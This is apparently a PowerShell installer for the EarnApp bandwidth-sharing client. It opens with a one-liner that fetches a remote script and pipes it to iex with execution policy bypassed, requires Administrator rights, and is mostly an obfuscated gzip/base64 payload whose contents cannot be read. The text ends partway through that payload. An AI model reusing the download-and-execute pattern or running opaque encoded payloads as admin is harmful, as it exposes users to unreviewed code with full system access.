# EarnApp Windows One-Liner Installer — Self-Contained (Zero Python Required)
# Windows equivalent of gf1.txt (Linux)
#
# ONE-LINER (CMD as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr -useb 'https://raw.githubusercontent.com/joykomuslimat-ui/REA-Earnapp/main/gf1-win.ps1' | iex"
#
# Local CMD (as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -File "e:\Project\REA-Earnapp\gf1-win.ps1"

param(
    [string]$ProxyInput = "",
    [string]$EarnAppToken = "",
    [string]$AuthMethod = "",
    [string]$DeviceName = "",
    [switch]$ForceReconfigure,
    [switch]$NewNode,
    [switch]$NoKillSwitch
)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host ""
    Write-Host "  [!] Jalankan CMD / PowerShell sebagai Administrator!" -ForegroundColor Red
    Write-Host ""
    Write-Host "  Cara:" -ForegroundColor Yellow
    Write-Host "  1. Klik kanan Start -> Terminal (Admin) / Command Prompt (Admin)"
    Write-Host "  2. Jalankan ulang command one-liner ini"
    Write-Host ""
    if ($Host.Name -eq 'ConsoleHost') { Read-Host "Tekan Enter untuk keluar" }
    exit 1
}

$ErrorActionPreference = "Stop"
Write-Host ""
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "  EARNAPP WINDOWS ONE-LINER INSTALLER (ZERO DEPENDENCY)" -ForegroundColor Cyan
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "[*] Mendekode payload (native .NET GZip + Base64)..." -ForegroundColor Yellow

$PAYLOAD = @'
H4sIAAAAAAACCu29.+1obV7I4+j9PsaJo.ghQjgcB2HHmTWAbZ.1nDTh0Q82YZNGqlB.bQm1plsCMzbf93uI.84TnS
U5VrXv3aqmF.8WTO/gUnIHWv+6pV.q+71/bH/z1kQ+TGr.HM/GjbjRvw7GQTyN.vGkYrXzPth/1Bxpk.TS8aNyYT9j
4Y98Pb.mL2ZjUasc7Sz13nG.urPx2B+xJ+zo8jLo.Bd5IlXrtjfu3QX86.YM3xVTD2Welms4zN.VewGTg7ZlDdSgr+
b.cdgbxtAeNANtywpe.MKr0RmHs9/UoYA1u.PWhoLxiNKp3bYNob.sFKrffMUasOf52vs.eLe9vt84ZLF36YuW.UsO
Ukyv58MGbTKr+.Jx8aGM1gVb1pcD72.p+ezSd+b+tH5bTA+.F8XOe+E1NQmN/sLe.+uMZTjHuDytQqFKt.VtnJSWt3
jR2NR/ji.B+onGF8xL5ZdfydG.NJkG4RhG1JhNw8p+.MB6yPkytNx3dsWmo.xuf1euFsPGU3gcdC.bzYdVCL/EqBgU
JmG.Q3/M1tlOGA4Dn4+p.VNvY+BuV9XrT4MaX.qz2Jwk93a4xXGfs3.fgSLcwOrCj31g3go.Vmkfq1BZFtPC0sjH.d
9Pg2sdW6/xlpTfw.xlf+4wPdxIu869IK.zuQDQDb0flZsY4+t.8WQ2ZdusUFiz34pl.6tLEHO9hcQcH/nQQ.9l1vd/
2boOcfejA7.8y1N/az4Jox6/rHf.C8eXwdUs8hOvD/3b.w7CfehoiXHKwXCmv.rBSbURRGjR5udhu2.zo/8cY+62wn
H02A8.8wsrOMcr2NPYKAA/.UKYTjPwxQIQu++HQ.n1Y7foQDb4fBeHrg.jb0rPzqr1zt+bxYF.0ztobRr2whE0IErb
.z7t3Ex+Kd0dxbXNl.5XI2psGx/aO3peJ1.mbHP7D0U9yvvwnjK.Ch9+PGPF6wKrwHL4.VxEAY38nHIUR+90f.jcJb
dq9bONrjDSRb.eJLRwtvIh10zGnjf.OD6kJhINfJd7CM3j.Y+ck/pHRwrHff8mm.gwhaKV6bDb07ZvzH.aqhU2C6wH
9nzzXK6.qZ07DyezMo3uoFJw.yUpFrFM9abEK4EQm.v1WPvduTFs5xZwRY.hTd8D/96HqKyz/cr.745XzMEDJoZ1ab
Tb.7H3rcPfofQfw1JuT./X15uNvHR//4nbUO.O93G/n7zmBBuwT2+.RLsKKwoExr5wlLvD.Ua6JYb8YeKrRbjna.3/
Wi4dvIu0sOvwCH.4HWj0+TLiYBfPyWA.9653val3Ko8wXQZw.GF63DpkqSzVPL4Ix.vAAA7SRejMKrGN7s.vHl7/qa
13zTeEKKq.4tmF94iTz99YNWez.oF+dfprC28NO58Bo.t3V4Oo7ja7wQ4GV3.s8Psl+q2EiVgU/Ay.M0rASkKhan+E
0+k0.uyft8+Y/muq1uEoq.sT+dTUQj7Q4VEY34.45t65y6e+tfHYTg9.5R+3Nk/FDdIOb/2o.MwDgP72pVTdOJ/g9.
xu9y0CeH54eNA74e.en034NWb9+dvj49O.2uYrjbFwr2bTyxeH.4evwGkoAjqscXXyE.W4nxQVS7/icA4u6b.F81xL
+wDFi0VL71R.DPfsyiUAhIeXcbHP.AJZelWil1xhOGn7j.9pUB7AlfYsMtaI/R.b8RIbJduvxBOT4Uw.L6u0PaAioL
Ev7Gg2.rRwC9bAC5+t7VnnU.H2iw0222WQ0uQLps.YPB42/zAQnlFq8sY.j8AIjwC/SUvX/jUM.uBKOR3flxx8YrBg
r.HPjXM2/KhuIW8uJA.3ND89APJgeDzji6w.l6wIWEJ+OlGf3tMn.uIsOG6/3m+d7HfhO.CMq8rRAjFTYKgIh8.2E/
8UoMvK8Xe5dV+.6PV9vEH5Xq+sYOVS.14+nYo/kASxzVFcZ.h1OWuj/Nd/pWlxBR.jLxb6OEV4D/8+taf.VvDWg+uP
JTphFQl7.DAERvjZY8qJETBZG.TQBHCb+8F+qJSDOY.zHm1GwXXnakXTUsf.gKaJzjY+vWm+eVOm.581xv1T4IyqUV
UVa.MqpcuSZcvfo/pdPb.J+XtUvXHcnEVFxBn.8aF4gG/9+EPt7Az7.kV83zxifHP9NzWH5.VcLg5++OOt3VM3FZ.G
M/bR8fwvGzMwEav.rqeM7aUABkjZOLie.wC3Vh4LXs6E3rmfd.E+42Ye0cIy7X7adi.vMVScoInneYxTQTa.Ks1iP6
on2hMF4Pa6.d91g7wcwGL2N0MLR.CKHy2Pf6aoxvZ2MP.ZibmDCzSr6z0OxSa.wNMAyGUkE6+9eDbU.hS68aFZmH35
fH58V.7M0WXSDMyh3/cDg+.WzU3g8ZCBzC9NARI.pXKibDtRli+Yu+yJ.PKrOdUw/NY5vQcCZ.buy9o7F2o9NJN8af
.zmvMQgvTaOZbr4/2.CHPRmg+zIbGq11ue.jHuOXTiaUJ3IBdev.0hgk38kAoIKttHAo.A4i/gkPRnw1n46t6.JqGZ
cSoG8Lc+CaNp.YVGBOgL9GNiN+sSL.49sw6mdVIQLjWX19.PVXj1YLuEAOGgzq7.GoUX3qgaTYJJdQQc.oiSIrutbz
zY2anUE.l9rmFrX79NnzeQTd./MW1OTTjLB7Yp4yv.dcFAgHZN45t5FAhe.jYIK9fIlGvwKi2Sd.xyIwO8j6CILlJA
pM.JnIlcWShcBWHu2If.T8Ui4vs2LHYCL8DT.E9iZ1vgyTOGCWSAb.lkVYJZ6Mgilbra+u.sU3HCf8ApYElOxn7.cc
+b+EgXd2gA0FXw.YeOsnHWQZ0F1h+QD.lSufbeIpnt9UDU66.+1CL8yfe6eUAnnwa.29tjTedpckWpAow5.saI0XHq
XHLGoUctC.NwYSTNbfMupvZtd/.n1X/qVF/y1U/gY9g.hhU4GfTXvBMalf/2.Kv/aqPxcPa2cPSmu.ylJVIi7i98F0
UFqt.ApjK50Bc6KcSgoB5.ZQU6OwJNBn1vyG68.EbAq6l4jSRds6owB.WvBYP7z2AsSj9yv8.pLStkZ325Wg+AFNy.
Rq9HU6R1rUdXU/b8.2bOtZ9ZIEOzFSIA2.msUMsOTQY7UKFVVd.lnB/TNLuPZ+mXDLx.Ep9bzZ8IzMb6iCIE.dhM99
YMALosLP4Ln.0KvHJwgUtpKawdD9.SAi5kmQ5jPl6Asw6.kuW47zgO7ADuKhSN.7ey3gLiPgN9EEtJo.CIl4vdeWaG
ku6ZrG.i+aTxkn3qLLfOtxj.jT3gEyUvXzpqd1pH.h419YDv4RvcDQZ4N.fS6Um0ud2feFhA4u.DKw0gcKDwpVfWPM
T.XhX46R1gZj9iHBnA.ogOWlLJPuBXW+148.uAi9qL+26CqweyZQ.HMEmxXB3ws2Oo2ji.mjI4ZLMhi+HqYaWL.IPY
YbdHYAwqd9mFV.MsL4fLVcXdRvEXa3.NbbvGBIp80nLCX7g.vW9Tz4Kgo6PBq3Ng.pM/imrEuj4RA0Spo.3QEcGLQE
MXUN9MfJ.wR7SgaUasMFMrThA.6iQmsF5jcvB9/9Kb.jablgtUozYMa5tPA.j3oWzBZomm/TiB7P.kw245jeDe6jnk
yVx.1pn/AF3/uf3uvg6/.2/eCD2ifCMIfHp7c.138UP5zWT7RlCp6Q.R6AGNPNa8f/JVmvE.b63yp7usZAquCCoQ.U
T5BhUB5VSP21d1W.hyqsOro9CPs+Qz6f.ppCtMpDSspzqgmQ3.WpDGjNkZcGdPLFOa.bwofzCkeeOMZDHud.WeeL5v
vu+NvJTzYB.kXWm4USoddZjLqSO.ATkA2P/AvOuLAHeF.efEoAIzgxT7y0mVY.xuNdeIr6LHj9zcQo.46uBD6gH8ZN
QPP3A.xBj5EGP/Ggp4ESz3.lRcxOUAc8g9wz96O.R8CKIKrreRGJXbTA.K+YCr4Ity1wzhW+b.HaRXjWed3T3z22yC
.Y4nDCB/mgauCQly4.6hWhE2AwFik/c8hF.4NSjZAUOK+wMlCRU.UVAiTey7j0rF4GI2.9fvYDdxz/jlAPL4S.veNH
Y2Bbm4UsGQyN.THU2Z1jHAMs3fuXQ.n0r93vFsBGXfAtKZ.MC21zOhHyQdxcqlG.3HXeD/zIV9IhlAbt.BkDXene0J
pLNENuD.5+sLyxrlgkHBHKaA.8f2RD382qvQPtu3a.i4estvlCPNj8pThG.vJVVUZdcXJHIzkpn.5PsTBpDRC4HcBM
YD.ztY7bwL0lZR+c8D/.CIcCGw0G7JJzx4Cd.Zp84ohsDUkTFJieN.DJkfF6or8V046iOZ.XjIFd1LwPmeBODlS.Tn
F81Jzm9eRALE5P.bAfJkVVXc4BM8bFA.ggH9CRX4/O1JU9dl.uKAvUEoxQHwB1BNR.V/3giqgXU99L2Exc.EdWCvlu
/Z7uwawBa.AncjjuuNAlwWQCiI.9CUFioovccX81u6w.ELWzULq8UoTf543d.g9bheYuLdblySchL.+xOYGZIYAui7
O218.4HMFVmU/7HkjouG3.tl78DGAwhcPKmvHU.uxgF8QCuSfe26GVK.HRBc8Knf6PcjOs+a.yfhcW9u6L51Wxafy.
5617ZDuIRklVM9iT.2uZPp1U6W6rXDkB7.byq7rcBBg1uzZghM.+bQtoi2xTrKM3fGK.KZvq+MBf4JYA/urD.Pg3ha
6klbqG63SKw.MxUWToHRmgbImlRu.UQ4Ja4hcRd9jQ6RW.uP5XA4DW5un7J+MG.XENicDSDK4ffS2Uu.0z86br1tAX
+g9r7Y.m0Wj5id/rooIy3At.kL6dAAnw62kwnU7i.+vq6NwmqwSS4vKuG.0RVic/ki6Hnjgfev.gFgC80Vv4PeAnK7
C.cfkXEKoA6tYNpMFS.7pOBKMSwUwQyF/gX.xiHnMbfZH4Uf/wDO.+wtct2qulaeschkD.zVfpcdiuoDEC4EX2.DJ5
de5/oO3vBKntA.f+BUBTpM0837DaBT./tHq7hztNomG3EgO.iQs2EWq3uZA0G0ml.Wqdqi44EEen2xlLF.l+wCNmuY
kLEaNHtS.LEMjve05VXSo83/v.X+wQsknWqLbFYn8w.Sr8lWSG94ccPEMhZ.vQ54pQmM9B00Ru+S.wmmxUtjqriCPp
KjJ.nzhX61uslBRcqQMn.JCFmZVskktWhlk10.iSEnpvU6eXCrrO1H.wRBeDcMxIQ4SIQBB.BCT37mGHRBWIY9RB.5
3Y95bo1ocK3o8S3.kBIPvAleWRdAR0YB.UOElVHOvMUXqrTGu.pl5joWR0Uorpb6jT.FEv4A67vXWqsfMWA.Ir/wgR
Q2MSxHjtpO.QwIeXBQjv+Nd+iVD.dAv8tPrWB4RkfB0b.LHtSm4lFhSaTyBlO.YNDT6j6AA5RBiVlt.Y5Pkh7jX1B6
LZ31v.wPBOAIzeA+TrVwsv.WQTLGY0FnNL85aDx.9uc1aVYPxaQmurzc.hx2DHqGZLQfSrFlY.c/PpBqsAcsWlYpWQ
.z3ER4gSOCBGnsJop.YM/M/xQAtWeWKyzC.Xq3xDfC6FcAtaNgI./bLKSRSIoQDSxf3k.A4IXsf8ayNNe2wOK.DNas
0uXTAcqWz8Ew.siKeYyWNQvUuSVbO.78vrWuION2XJx5CD.riTU8RaYx5FmF4uf.sc97OPvnBnFYjHtR.MJnuBpGUT
Lc7HXqE.tznhPvOBZu4JHpGy.w6mWqwQWRGxuVWtM.mq1oIaYJPHj+1YVd.HCF1eAgVUOdeUlMo.6JFJw5wK52bRCE
cb.xqwZNZAU2T/aaew3.2u3dRrchKxpmNFiw.nOa5jNGdE4O1iPhT.ozaPwE44uRNbpWfF.rXr4rlkwgINC8aoH.pB
eXgo7CoTdSoJAA.1RR+0TQRTa/XW+8F.9LGyWd18Wqlt1CpX.L37+qfeT168CIVUQ.C9RtHrT5gvCH+FHL.9pqfJoB
tKo2oN0Be.wV3FfnjufypoqMyC./+L4QjAIO4Ng1KdV.cjZ0jEaCMHOcJ0og.C2rzDNo8iy9AeZvF.NcPV8vzp6qIt
tUWp.4wuC+8cYcEanBjZI.dktHV7ag5PHCSgLA.BPhEhmSxidYMuBtf.6DVwQp6JUBzTWXNv.uTHJxdhHAXcM16nB.
iBgArYvIi0rqVbaq.m8wybHPjkO5mJ4FC.upvxUhjEtp5bW7oa.8t3IKle86/7zp98A.u8CE5iEXnC8ZBTpQ.i7Zjf
xT8chVMB7ML.Us58+ujFKOedras+.1iOYDXCQ8foI+Pp4.ui6vnPWstUpiEb0V./I2WAubAS8nKxpvN.OCdums496q
qd1ElX.ff84/7w7TvtUn/bX.SG3eaahf/tRPzVPv.gImMQy8mtjZnOZc+.+HoW80+/US6NAraY.tlx1n39u65pAAe/
J.Mn/++TVNYh2ErWhn.3sGDXqSpbWKZHSWz.5SPGQHIvLq/zOIf6.9va2KsYAHOP6xQwg.P17nTyob1drTai11.okR
5/ph/yXNErWrG.42nO43k793jKZlKn.01zhB5AOhKuWJB1u.OenwGANehnS41chE.t7E8Grk10chCEDdL.Px6YZ6Aq
vmZrWVC1.NJoSJykbRxkTFSvx.OHM0O08jvqda2Zt0.egvG8dQbjQBOSpZ4.pPJfvzWPf+FCEhzq.OXxFNFir/gRX7
bOf.LFF9f/R3uL7htWB6.jwHzCa8kYnoVdnAa.ZKC4Vt3uccHifmsb.2XPmxgK8a2EuQF8Q./6QeVG9Q2xHacnU9.L
y1GSdVIS7xxsX/D.lyzy4+sguaZ11XDB.sK2yJDDKaSIthtGv.TFnMsw360TeTZvI7.uF3adh3fatE4zKEb.3Ql3BT
GqNWMXxeda.9fnPmwXLUsQW1AjD.wxE2tq338yIKrgbT.vjf1aEsBlKZBb90G.JDEGTcpm3yKyB8Op.pJCzsaSM68E
r7BKZ.azgR/aeLOPYjZTSM.PyTdzZCCpyQzehny.ICADQm0jfI7NEyNU.qJ0LdFAMPBv3Z4M5.GIJDO5EHr2nj0fiS
.7eweEuZP0WIpcatD.fgggWvpwADt2Vq8f.o/1Nae5GrbPawes1.VgNIPXhdlgju20iZ.n5KUmQzWuAKHO3qw.Elyq
ZGDPpMVOa3//.vPO+1d15x35glmbt.8QeXICy1Y0rqflHu.JAX1sXrhDQsLzCfI.Jj0Y+wbbW9Am/9vF.9jvB1Ra0c
T88bdtP.0foanp4kyjY6HXj6.Xj5t/qPd3Ok2d893.W8fwAVZs21IhyGKp.dd7W1lKFFa65T6g0.PzM9kSeAscy321
ZZ.hF2pLGodVREZATCS.SVNjNKIWSmoF13Sz.8FG5kpVXbAKDXPCm.XnTlT8+BMEI/vDXL.c+8cTyM9n7sdeIx2.ON
gpn4K63tpvqGN5.BtDfnY0CZKSk5Q4Z.FF3PPAYPgNaAo4ym.ptwQ/9uZNdEguF+2.Hkp1EtdgOOZAuOKk.qMtw+TK
C8SqMTqI1.rh/U5kh4WUpch8X+.OQtuPNyGOovJyoQ7.FsRwm3IDiqvL2nnf.74UoX48HeMQz/P6f.sMt5/v2G0geK
ko1v.5At9RjWfYzV3PMXT.w1he99Odo8M3rbdw.FLvvLF9TbMX2Kj1u.7h81ds/f7DfepktW.Ix8vE+5BKn0708XS.
IrGVYmd3L7tChnWW.qAowYc7WriqcZTsn.7ebxb63O0fE5ghCV.EfVODQCC0mLwne7u.0Uk3XViP2yoLl+ac.sud+J
NvePeycv27s.7MEdRqttz3Mcn194.vSHcjB+B4MTmG8dv.m4gDE66+vH0Ll0Db.R+8PaWdchRMYZsV0.mFXrZrvNYo
FWm5kL.W/v5RbWGNlg18f6g.0dkz3m8+e1bdfPYU.TbQsv9tkD6b3LcBU.9/j3893mfuN3UewZ.gOS75s7eObBDsG+
N.fXxY21gpHjT+cf6m.0drXLW7yNYWrBYix.jnj4qlR4UaV/nJil.f4WybLXZ1v7N8jrL.MBOxXyZMReyXbnOR.ZAu
XnGKoXvsFCpXA.JUh1hCO4D3f0xLhB.h3wPy4h3Yqvd0QMv.q7d7sACtt9ZOFdTL.9nHzt3N+19JuWi8P.m81dOKoN
o1/OMsgC.zfZ5a/cfZtMb6p26.oc93GrCydsuoGD3v.NuEXUpSJbmHAwtb3.HMspytgtgRMH6iGO.1BI52O7UOvjCv
lad.X8dXWsbHvWULH4pE.eu6iFVlFeNGt3sFP.5eCg0u+zd+/q19f1.OF4tY6yF+CrlCUEt.aSU3a/T7SRffBG6q./
OaNZr4YQh6vX8sK.RE8NLVEq++EV0i56.khPoco2cYJ4/hSl7.n17fTYmse7b5dPPF.i41cxk3YSMqy6TIQ.gihOaW
KZ+ayJYteh.JufMLwOT+VKjc7Jf.U7hGpeRLWl7yPrv4.Bji3xb3rhlAElvK9.FlNYuANZ9ktpGx0j.8AjyuIKKS3h
5WqS8.vpjJ2UGYVXDbV+FQ.CBzYbDQ13MgJdOLE.4qQbzD01LTmIvFsk.c1F0wDspJ4CEDwzt.zGRZHHVPgWraH10U
.e4BXOudgR7JySTia.jezWyqY7WuF7kme4.BrTYzz1hyEerPsft.PeV7gr/l/vHaFkR0.PGAVmp8mgMb8Pkdn.rbY+
uMHEtNyBrznt.u2xLnGzMDS1mHPy8.QJnYXM4rfj0Ilg0n.V7K979tyLW6ITd60.rwzLu5xA+wiwmAE9.Dj521YnJc
OzIjboY.32BSSFcwliElTnKa.HZnd6AspC2PZ50t0.RszzgpGaEPDQgCqy.gcXMt4aiNRqZzXrP.Qb3Up48y6DZtsT
xh.sXnA5NN6vRUj1XAU.kVVoCUoZIK9cZsV3.4YfcTHkhx2VrCAfe.0K8Q03kSjfQIBoat.3sT4PDOf3xpfYsA1.PI
4XdwwvWDhiZoKb.HHHxM690D8RosWSv.BawgxrVIPpzcll8V.Pw/QtW1yX0hjM7tN.XdCcMTngDO5ioKBH.bwGgbr0
7J6VR5O4f.yr7/mL5WdgH7kHMQ.53uDT6wgfErWNwqs.Iqzd33jXweiOewsv.sPNPK+bSJ+a82kIj.10uvB3AXeDGZ
AWq2.CWkWV6VDAO534WTx.e2hNzqKQOMT2QDth.pJRzrz6j9hNnG5B2.hfso4Cod+AAVPfbE.Grh4eJ9uM6+ekTYk.
g/YwgOCVvYBykpqt.oHbk5BNWkdYqq7L2.c7vKZWvc9z/p5rlb.N68X8JdZhFhy5Npy./j4Fssf9CcWcBMbJ.Ca29b
+qM8uc5pOSE.EJq/CRu9lAdKmgw2.MYeNJI79OBzdCMxo.Ej8Y/iNpvKwe5jKr.lwNUle5d2+nBmBNu.ArvjmHsFID
sn5oT3.jx7Sov2ykRP58RJk.Q+u3YTR82MLjSM15.4fdqqy366obC433e.4nO4N9cfmdPXdxg1.gBCKSXwal87V7Zo
4.buKgpePUIHWKrvj0.5eo2RSRaPn5Ymrz7.uPBI/e/y8dP0r0AA.yCha+jneNCxHdrsw.InbN8WKNtd4w1VhG.hym
aatk+stpNAD8p.CxDMUqufIP3T833g.UtojQBa4OxtT73GJ.b/F0Nm7Zu/xgx85U.5WWcOzlt0KuhHFB+.2VRfeKgD
NdR5UJE5.YinuFLv2jCDDaDNj.UMbALF8AR9eZ8/26.rjedXc8B2vxL8O+c.84MmaeKzEg2JfNxk.PDmoxn3eLDjnI
UgV.pP+pcJ2SAMB985pU.AMaRN3jvhP4ghVkT.FxoaZMUJzlgQK42+.N0FTsNye4ki+zGJ+.gZ1MNGHBLdks0vh+.X
ihCGtjVLOjzcISK.ynsLj5IyliuaNfA3.7/b2D+qnnd8BAA5O.d2ZRBOPF0UbhCNDW.qQgEEJ92e5NgctrG.mMo+ak
dPVfPxKXVq.U9pFbp1yGHPxdJKl.NxZejMXJwRuNKEsF.oGEmfjS9Y3Z9GX0A.f+Og/cgdR6Bc1SXm.WIagDxRADO0
wl1SP.Y+4Dyasqck8tA8co.sO7qBs3JPJWrVpN+.nHCM5KD2ZDvJCZjk.uqTTz1M0uuIbcHU4.w8AhK91WvDvoTZhh
.n6V5dAqW2JnANEtq.U9Kuq3wexGjw5Vso.DvlqcUbxI7eFg8WE.rqfdsMIt1CikkuTs.SnwNy8juTgBUnuaQ.hmDX
pSRWWOP95ZaI.AKMyrEAbMrSGhYdW./hNwRudhoJ2AWGap.CjPl3Um6LJ6GMC29.Pk6haBIxL8LMkXcr.7CMdItKkl
rhy7N0u.pYmQAS+xi5S4U14K.agxfJFy+icJrgkyr.ghalYk1hN8hB1YUO.DTYAymSI2/Vg+hot.BATjGZiB075Ugj
CA.q+tlQQU7R8NUf5qE.lFy6I05j6YFJxMKh.3Hykwu9N3Q74Dxp4.csyv7GGUc05iIfaz.zA9ToJnDCDGYCDO5.9c
vRLB704cLKZLWc.CEqAZ6XV7oYtVF26.mKPiRYJ1V+ww4Ev0.ovWJd6q+9SUfT9pF.QRl9aESRd4cWh5gp.AstelC3
RLleZfngd.TMVoKP9ANzyBAW1t.QvG1FJ0pR401YeDt.ktS73ngje9SJVmGI.fGwfZgG2zmvkGmcp.awXG/i2WLVel
cKBU.Tom7mp96o1nf7yMR.cIzpLmK50B/Ozoo+.f7sT9CMlK/9ezpKJ.t32gIOL1ndbuMVqJ.TkMWhxEqK9BuZ0TB.
pjiJEVHzzOtFIQC4.pLcrSc6VrxEFG4Al.MElZI9THeMrNmZ0j.tFESlc3SSaqwn7xF.GfFzfdUgqCckE3eF./BTMO
b3PqZtzDoLL.t+cFD+XYMh1BdGvT.bCiYHM6umSY69OmR.09BliVFhqlM+BBku.RML+huGSLR99eiN+.YLUGI1bawo
hoogG4.HSoXiAqNUsb4yJKO.cdUjjpSXpaHoQj48.4uQgL/6ElUqVC9pK.LJjuwaC5NNQAVfqh.3dmZwU1+zWmLs1e
f.Gan4VNMvWZNH9sAu.TZ1tUUDwNiFY1eYX.SyxPbWEkwz4fQPHa.j65EpSS8BjcErLzZ.lAadV5RbzrlZ1GsH.N1y
TTZeILPahUjvD.uKqwLrXUZSzHsGD2.smG1APCgqdYgec/x.d9w+wxpCRu9qhKph.p2K8KPCBXi+JK9HZ.JozI7si5
jLyb1DJa.yyUacUTjoU5Rp1ks.pdC1qlZxvTS7wMUv.ZKhR9ZL5xjiYnpcs.8ER5XBmh8kWpyshn.Tzd/fvrz8582f
35W.tgnJfHNIINaCyyqB.mrJFwpPJ6K6izfUM.SyIupDdVk/gE9R3w.7CIMR3BjjL2Lkb8X.G4UiqVHR93a2TZis.v
5JE4vxxatNtczhS.sKEDIxTuF5Kb/1jR.92xJgDWAbaN7W0mw.zwof0HSdW66fscNw.7A2nOAeHXftGueoC.Lr5rYh
vFSgKNhXDw.WWwOaWLlrtx/gbXf.NjbACBOLFclqx5qA.xcOsPOaiCdqh7cU8.OKU0hN71LwH9Aoep.LKIvYLOjCv1
mjb1u.6w26iQiL8yi8DEbk.ezGbUpjZgP12sL7f.7eyUXSzX5W3npicY.Lhk5snAwieFpIQc7.xasLSzX8rLhbhLNj
.HtgOwYyJSIR5ujD2.s2OHcWzT7NCQUXzY.pajXa+3ZxSjorbWj.4IasEpt0GPqsG83m.kOFmbDa+9odH3Wad.tcYp
I/Q19noU9oYs.gp2NWWP/feN3HqAv.CjBULGWfondV0dJ7.n82AKvA/eXARWnTe.OsVhJqqM1NUCV8Vh.XVStwLA9d
ENkYRRc.kYYf+NtLYEOZYYvM.StruuMxwA0ZhOEFL.aXiz+ZMwBHhRZkHM.DpvolHWBM/D7qV6A.HiV3aYap8krHb3
Zq.P9derGOs2Ao9L6+x.3Xc7gNyf/1R5/gK/.AddfErbE68KQuP5s.q7wmmmYUUK/EG50o.Xe+6Fd4V2sFBSxvc.un
aSyR5xY3+fhdMB.HAURF4rHQIdm8A33.r6DUfyycTS/QSwrA.nU8S2ny9f7Sz19w1.nQ2+4yhiHGKuQVJN.U4tkLC3
I70pt87l1.R6DxtJReV2gPfrLe.yV3ZTN0uggri46Rh.atPsen2zcun/dFm/.hJ/5v7CXS7+3Ua9X.FhfmNcpqnsBM
c1U0.79nN4FgyIWE+6Y0b.435rfBl5etA1aW/C.Tco11NHX5z9Ls/f1.2nN68tNmtfacP9jk.a4UPXhhFNjefijae.
0ld7Bde3NgtlKwKk.wNr5osiZcyDSQDeA.LTOFBmpVio6OJOzu.HpAZN/6I0fEvwccx.xumEo7KO0IzQDTc5.FGMUZ
H6GMgfzlGLs.cjgucDqUlXbqojDD.zUpngMpep4Kdd3fa.hfRV8odCkBVuFUlZ.9yTMV4QXP0dZFeHk.wpQ/SUUlBo
TWzbbo.BEj5SupU5Lq/lp7g.ye63nCC0brbFQZ/M.TxB8K88IDJ895ZkM.4J768xfj2dafshwF.6te2UrHxxZ+8NIg
v.H31lUmshJyUxcl78.mpe426xyJ7iY5FGV.W6QeTOc309fNzGUr.EDhU6/YmiLA5521h.NAtrG2hS0L35cKTR.A6F
IUdnGj3w5kRKF.va+gJ5+6bxGjAG3j.T6aIIzmt0GoDiuTu.hMgbcVoFaQPEoLEi.EB4AF793HglBPgQd.alM2wiUw
Bbr3trZ+.3nDhExvASlk3r96A.3ECF2hi6rcRi4wWF.UwHCjhb32RZdTg9b.X0AAMB6cZvznrHPm.EtqKq4WofdnFl
ABr.rKZBo6oFXeqICU5J.sZ9mhSe2Q0VxolRA.qrjxMuRS2VeJZCRQ.iyKSlkXKWlEQj3Kt.UqTX8LKQFMdMKBmQ.z
Pxj1qI6KEgT65iq.GZqyWIcmZ2mAa8vZ.zoe3r4e7peEvCw7V.7hswKJYwr6Dk3hRZ.SASbQq54fZc8ZDZj.QVUiVC
Y4McGtEbPG.kS0g4vLDDv/jEGdO.2mMBcs0+zsQnPP/5.K1CscWvmRAvF/jiG.KvveON+9+5CFfhTC.7yuXmqjA5Rd
UrU5u.LGsDeGvnAEeC9xUJ.clQg7YctJjb3aGsp.xvb119UjgqNJgXFp.wjoa26HMKyH+KP3L.j0L+bOR7wwdC5yPQ
.3tm3uCEOyXcWk/Jk.FNSuOCXIbwzKmstJ.S5d2Rqgqe+eN7zyK.RvFEhK/JkBTDezjn.6ygkE2lCg38F46FM.SZe0
WdbqAXEhPqZs.PS1Tt8dANjiCbLM9.Bo6i1kSaqk+4WoLb.NPNQYgdIVDw1wjsl.xMXT3iQz1QDmNfKB.GIB+EykHi
l5E6kqo.XX3tXwVj4RFSMoYk.RkMWEOKPobYMh9SA.F1Ub8d24994LprBx./ZFfxY9HY7+kZ7DG.kpZmPJHMkIKVk8
c5.jaSJSczEOLyorMXB.1J30p0Q3IWv+Vcot.ZtBdUlMUDhf41Gj/.zPv0bvHECm7vArFR.bte3stsCS+w+mb+X.9H
6X+e5alKYzOAHA.FJJLszGpFgm1lIqf.gwkdCjwPhnLP4TS0.Ii0xl0hUkmlHJsPd.Sx2hbFNVVR3Scd25.vDqJkEO
2XAppJWgN.WHGGDnzSQXBQSNpO.fPM0KSpxsh0/SsVA.DiY3T42YyPQsJpyQ.ejoIbys+RsBJvkGx.QvJZMgvANnue
LKJy.AmBwkeRLnaDFXOk/.CslyM1p+KOVP/jBM.iMvzgubxLDAlvSyV.jyFsQ+GPcaGcSAWD.GV42f/mhlmigl2l7.
rx2wj4RTtEjqMtcg.W6GOc1YJYmVGdeCN.vSvS5lQxg981eWBW.KQoRJrmP+jyJ9nm1.SXIQfHkANx3UMfLK.Fs+Ti
bTvyy5rUWUd.mkrfaPh4l/TcxKKx.QnbaFVgn0yEgNHMp.l5yMq8PXfy7iSPtn.SwyhIwPMM+DOahcB.AMePGVRg2I
V0RL98.7fhyY3Q2hqygBCl/.sB082ZXmFREvn/8k.NOdT3EQVuOeDHZjm.zKIRRLCabW0KIJ4g.V8/+ZjTD2fiVBDa
E.o9oUCBH6zYP8bHS5.KFjmt8j+xMf8tQmg.gskD0j8Fk6V8L6F4.dq4nR5jKTLikDIsq.vaTpG5eMpmSkME68.qr7
z4uanIGGBJUim.ZFkkcEvll+kXSJEh.XoWGSs+IlNTUq3tS.czNRfnVKSfMwqEXY.diwhMWgiC6fMWSpO.OHq18os6
X0pOO7tn.WYagiadO47cxGW1R.HzZhljDMgIKLTTJi.ruvEvjC0RexEa/g6.DT56yGIURmLTG+TK.BRNrr1E5bXKUs
APB.xicOc6NEvlKoxX0g.cphPK35PpNE+Y8WS.agGTNqocryURZZBn.kCKLorTtUDIaRjyD.azi1HNiB3JPEIqyY.k
49NS8V0vBm4OtAY.xu83xndZ8YjFelNr.WSZdMk5ZcllTewDD.MG1xUojrmA/oK7Yi.M8RKJ6vh/DGjnGuW.CvIyFx
